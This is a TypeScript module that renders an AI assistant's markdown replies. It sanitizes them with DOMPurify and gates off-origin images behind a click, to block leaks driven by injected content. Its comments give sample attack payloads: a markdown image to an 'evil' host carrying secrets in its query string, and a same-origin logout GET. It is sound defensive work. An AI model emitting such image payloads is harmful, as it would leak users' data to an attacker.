/*
 * Markdown rendering for assistant replies, matching the existing WebUI
 * (www/js/ui/format.js): marked with GFM + line breaks, then DOMPurify to sanitize
 * the HTML before it touches the DOM. DAWN's output is trusted-ish, but tool
 * results and web content flow through it, so we sanitize as a matter of course.
 */

import { marked } from "marked";
import DOMPurify from "dompurify";
import hljs from "highlight.js/lib/core";
import bash from "highlight.js/lib/languages/bash";
import c from "highlight.js/lib/languages/c";
import cpp from "highlight.js/lib/languages/cpp";
import css from "highlight.js/lib/languages/css";
import go from "highlight.js/lib/languages/go";
import ini from "highlight.js/lib/languages/ini";
import java from "highlight.js/lib/languages/java";
import javascript from "highlight.js/lib/languages/javascript";
import json from "highlight.js/lib/languages/json";
import python from "highlight.js/lib/languages/python";
import rust from "highlight.js/lib/languages/rust";
import sql from "highlight.js/lib/languages/sql";
import typescript from "highlight.js/lib/languages/typescript";
import xml from "highlight.js/lib/languages/xml";
import yaml from "highlight.js/lib/languages/yaml";
import { emojify } from "../util/emoji.ts";
import { tagIfDawnApi } from "../util/dawn-app.ts";

marked.setOptions({ gfm: true, breaks: true });

/* GFM task lists: a text glyph instead of an <input> (inputs are removed from rendered markdown),
   so a checklist still shows which items are done. */
marked.use({
   renderer: {
      checkbox({ checked }: { checked: boolean }): string {
         return checked ? "☑ " : "☐ ";
      }
   }
});

/* A <cited> tag a reply mentions (DAWN removes the real one, which only ends a reply) is text,
   not an element DOMPurify would drop along with the word, as in DAWN's WebUI. So is any HTML in
   what the user typed (`user`): it shows as typed. Any other HTML takes the usual path. A block
   keeps its line breaks. */
let userText = false;
const CITED_TAG = /^<\s*\/?\s*cited\s*>/;
const ESCAPES: Record<string, string> = {
   "&": "&amp;",
   "<": "&lt;",
   ">": "&gt;",
   '"': "&quot;",
   "'": "&#39;"
};
marked.use({
   renderer: {
      html({ text, block }: { text: string; block?: boolean }): string | false {
         if (!userText && !CITED_TAG.test(text)) return false;
         const shown = text.replace(/[&<>"']/g, (c) => ESCAPES[c]);
         return block ? `<p>${shown.replace(/\n+$/, "").replace(/\n/g, "<br>")}</p>\n` : shown;
      },
      /* An image in a user's message shows as written, never loads: user rows carry outsiders'
         words (an inbound text message), and a same-origin image is a GET that runs with no
         click (`![x](/api/auth/logout)` would end the login). */
      image({ raw }: { raw: string }): string | false {
         return userText ? raw.replace(/[&<>"']/g, (c) => ESCAPES[c]) : false;
      }
   }
});

/* Syntax colouring for a fenced code block that names a language this knows (each grammar is
   registered by hand, so only these ship). Only when the caller asks (renderMarkdown's
   `highlight`): a finished reply or a document, never the per-frame streaming render. An unknown
   or missing language falls back to marked's plain block. hljs escapes the code; its spans then
   pass the sanitizer below like the rest of the reply, keeping only their hljs-* classes. */
for (const [name, lang] of Object.entries({
   bash,
   c,
   cpp,
   css,
   go,
   ini,
   java,
   javascript,
   json,
   python,
   rust,
   sql,
   typescript,
   xml,
   yaml
}))
   hljs.registerLanguage(name, lang);
hljs.registerAliases(["shell"], { languageName: "bash" });
let highlighting = false;
marked.use({
   renderer: {
      code({ text, lang }: { text: string; lang?: string }): string | false {
         const language = (lang ?? "").match(/^\S*/)?.[0] ?? ""; // the first word, as marked reads it
         if (!highlighting || !language || !hljs.getLanguage(language)) return false;
         const code = hljs.highlight(text.replace(/\n$/, ""), { language, ignoreIllegals: true });
         return `<pre><code>${code.value}\n</code></pre>\n`;
      }
   }
});

/* Expand `:shortcode:` in the assistant's reply, mirroring the composer. Only
   plain text tokens are touched - `code`/`codespan` are skipped so literal colons
   in code samples stay literal, and only KNOWN shortcodes expand (emojify leaves
   the rest verbatim). walkTokens runs before rendering, so mutating token.text is
   what the renderer emits. */
marked.use({
   walkTokens: (token) => {
      if (token.type === "text" && typeof token.text === "string") {
         token.text = emojify(token.text);
      }
   }
});

/* This module's own DOMPurify instance (its hooks touch nothing else in the app). */
const purify = DOMPurify(window);

/* Reply and document markdown is untrusted (the model may echo an email, a web page, or a tool
   result an attacker wrote), and replies re-render on every stream delta. So nothing in it may
   fetch a URL by itself: only <img src> can, and that one waits for a click (gateImages, 4.7).
   Everything else that loads on its own is removed here, and nothing can forge the click-to-load
   placeholder (no forms or buttons, no data-* attributes, no inline style). A <style> element is
   removed too: DOMPurify keeps it by default, but its @import / url() fetch on render, and its
   rules restyle the whole page, not just the reply. So is <template>: the image gate can't see
   inside its contents, so an image there would pass ungated (inert in place, live if anything
   ever moved it out), and a reply has no use for one. A class or an id is removed as well: with
   one, a reply could take on Aurora's own styling (a full-screen overlay class covering the app
   with a fake prompt, saved with the reply so it returns on every load) or a class the app looks
   for to read its state (a message's "Stopped" mark). Nothing rendered here needs either; the
   image placeholder's class is added after this. */
const FORBID_TAGS = [
   "style",
   "link",
   "template",
   "video",
   "audio",
   "source",
   "picture",
   "track",
   "image",
   "feimage",
   "input",
   "form",
   "button",
   "select",
   "textarea",
   "svg",
   "math"
];
const FORBID_ATTR = [
   "style",
   "class",
   "id",
   "srcset",
   "poster",
   "background",
   "xlink:href",
   "ping",
   "action",
   "formaction"
];

/* A class is forbidden (above), except the highlighter's colour classes on a span: only its
   hljs-* tokens are kept. A reply that writes one itself gets a coloured word, nothing more. */
const HLJS_CLASS = /^hljs-[a-z_-]+$/;
purify.addHook("uponSanitizeAttribute", (node, data) => {
   if (data.attrName !== "class" || node.nodeName !== "SPAN") return;
   const kept = data.attrValue.split(/\s+/).filter((t) => HLJS_CLASS.test(t));
   if (kept.length === 0) return;
   /* Written to the element: with forceKeepAttr, DOMPurify doesn't apply a changed attrValue. */
   node.setAttribute("class", kept.join(" "));
   data.forceKeepAttr = true;
});

/* Any link kept with target="_blank" also gets rel="noopener noreferrer" so the opened
   page cannot reach window.opener (reverse tabnabbing). DOMPurify already strips
   javascript:/dangerous hrefs; this closes the target hole on older engines too. */
purify.addHook("afterSanitizeAttributes", (node) => {
   if (!(node instanceof Element)) return;
   if (node.hasAttribute("target")) node.setAttribute("rel", "noopener noreferrer");
   const tag = node.tagName.toLowerCase();
   /* A URL only where it's meant to be: href on a link, src on an image (gated below). */
   if (tag !== "a") node.removeAttribute("href");
   if (tag !== "img") node.removeAttribute("src");
   /* A reply's image/link to this origin's DAWN API must carry this app's login tag (DAWN's
      per-app logins), or it loads as the WebUI's login. No-op for any other URL. */
   for (const attr of ["src", "href"]) {
      const v = node.getAttribute(attr);
      if (v) {
         const tagged = tagIfDawnApi(v);
         if (tagged !== v) node.setAttribute(attr, tagged);
      }
   }
});

/* --- off-origin images never load on their own (EMAIL_PANEL_DESIGN 4.7) ------------------------
   Reply and document text can carry text an attacker chose (an email the model read, a web page, a
   tool result), and a reply re-renders on every stream delta: `![x](https://evil/?d=<secrets>)`
   would fetch mid-stream and leak. So an image from another site renders as a click-to-load
   placeholder naming its host; data: and blob: load as before. A click loads it, and that URL then
   stays loaded across re-renders for this page.
   From this origin only DAWN's image store loads (`/api/images/img_` + 12 letters or digits, judged
   as the browser resolves the address): any other same-origin address is a GET with the login
   cookie and no click, e.g. `![x](/api/auth/logout)` on an older DAWN that ends the login on a GET.
   Such an image shows as its alt text (DAWN's protocol doc, "Images in message text"). */
const IMAGE_STORE_PATH = /^\/api\/images\/img_[A-Za-z0-9]{12}$/;
const allowedImages = new Set<string>();
/* Marks the placeholders this module made (sanitized markdown can't carry data-* attributes, so
   this is a second lock). From the secure random source, which every browser offers in every
   context (randomUUID exists only in a secure context, so a plain-http address fell back to
   Math.random, which a page can predict). */
const GATE_NONCE = Array.from(crypto.getRandomValues(new Uint8Array(16)), (b) =>
   b.toString(16).padStart(2, "0")
).join("");

function offOrigin(src: string): URL | null {
   let u: URL;
   try {
      u = new URL(src, window.location.href);
   } catch {
      return new URL("about:blank"); // unparseable: treat as off-origin (fail closed)
   }
   /* Inline images: a raster data: URI (as isSafeImageDataUri allows) or a blob: this page made.
      Any other data: (text/html, svg+xml) isn't an image this view offers: fail closed. */
   if (u.protocol === "data:")
      return /^data:image\/(jpeg|jpg|png|gif|webp)[;,]/i.test(src.trim()) ? null : u;
   if (u.protocol === "blob:") return null;
   if (u.origin === window.location.origin) return null;
   return u;
}

/* False for this server outside the image store. "This server" is the hostname and the port the
   request will use, whatever scheme is written: on an https page the browser upgrades an http
   image to https (port 80 or none becomes 443; another port is kept), so `http://<this host>/...`
   and `http://<this host>:443/...` reach the same daemon with the login cookie. */
const portOf = (protocol: string, port: string): string =>
   port || (protocol === "https:" ? "443" : "80");
function ownImage(src: string): boolean {
   let u: URL;
   try {
      u = new URL(src, window.location.href);
   } catch {
      return true; // unparseable: offOrigin's fail-closed path drops it
   }
   if (u.protocol !== "http:" && u.protocol !== "https:") return true; // data:, or this page's blob:
   const loc = window.location;
   const upgraded = loc.protocol === "https:" && u.protocol === "http:";
   const port = upgraded
      ? u.port === "" || u.port === "80"
         ? "443"
         : u.port
      : portOf(u.protocol, u.port);
   const ours = u.hostname === loc.hostname && port === portOf(loc.protocol, loc.port);
   return !ours || IMAGE_STORE_PATH.test(u.pathname);
}

function gateImages(clean: string): string {
   if (!clean.includes("<img") && !/<a[\s>]/.test(clean)) return clean;
   const tpl = document.createElement("template");
   // eslint-disable-next-line no-unsanitized/property -- `clean` is DOMPurify output, parsed in an inert <template>
   tpl.innerHTML = clean; // inert: a <template>'s content never loads or runs
   /* A link left with nowhere to go (its scheme was dropped: a `conversation:` link DAWN lists under
      the reply, or any other) is its words, not something that looks clickable. */
   for (const a of Array.from(tpl.content.querySelectorAll("a:not([href])")))
      a.replaceWith(...Array.from(a.childNodes));
   for (const img of Array.from(tpl.content.querySelectorAll("img"))) {
      const src = img.getAttribute("src") ?? "";
      const u = offOrigin(src);
      if (!ownImage(src)) {
         img.replaceWith(img.getAttribute("alt") ?? ""); // refused: its words, nothing loads
         continue;
      }
      if (u && u.protocol !== "http:" && u.protocol !== "https:") {
         img.remove(); // not a loadable web image (or unparseable): nothing to offer
         continue;
      }
      if (!u || allowedImages.has(u.href)) {
         img.setAttribute("referrerpolicy", "no-referrer");
         continue;
      }
      const btn = document.createElement("button");
      btn.type = "button";
      btn.className = "md-img-blocked";
      btn.dataset.src = u.href;
      btn.dataset.gate = GATE_NONCE;
      btn.dataset.alt = img.getAttribute("alt") ?? "";
      btn.title = `Load an image from ${u.host}`;
      btn.textContent = `Image from ${u.host} · Load`;
      img.replaceWith(btn);
   }
   return tpl.innerHTML;
}

/* Wire click-to-load under `root` (one delegated listener). Returns its remover. */
export function wireImageGate(root: HTMLElement): () => void {
   const onClick = (e: MouseEvent): void => {
      const btn = (e.target as Element | null)?.closest?.<HTMLButtonElement>(".md-img-blocked");
      if (!btn || !root.contains(btn) || btn.dataset.gate !== GATE_NONCE) return; // only ours
      const url = btn.dataset.src ?? "";
      const u = offOrigin(url);
      if (!u || (u.protocol !== "http:" && u.protocol !== "https:")) return;
      allowedImages.add(url);
      const img = document.createElement("img");
      img.referrerPolicy = "no-referrer";
      img.alt = btn.dataset.alt ?? "";
      img.src = url;
      btn.replaceWith(img);
   };
   root.addEventListener("click", onClick);
   return () => root.removeEventListener("click", onClick);
}

/* Render markdown to sanitized HTML. Links open in a new tab (ADD_ATTR target),
   same allowance the existing WebUI makes. Off-origin images come back as placeholders.
   `highlight`: colour fenced code (a finished reply, a document; not the streaming render).
   `user`: what the user typed, whose HTML shows as text (DAWN's WebUI renders it the same way). */
export function renderMarkdown(
   text: string,
   opts: { highlight?: boolean; user?: boolean } = {}
): string {
   highlighting = opts.highlight === true;
   userText = opts.user === true;
   let html: string;
   try {
      html = marked.parse(text, { async: false });
   } finally {
      highlighting = false;
      userText = false;
   }
   return gateImages(
      purify.sanitize(html, {
         ADD_ATTR: ["target"],
         FORBID_TAGS,
         FORBID_ATTR,
         ALLOW_DATA_ATTR: false
      })
   );
}
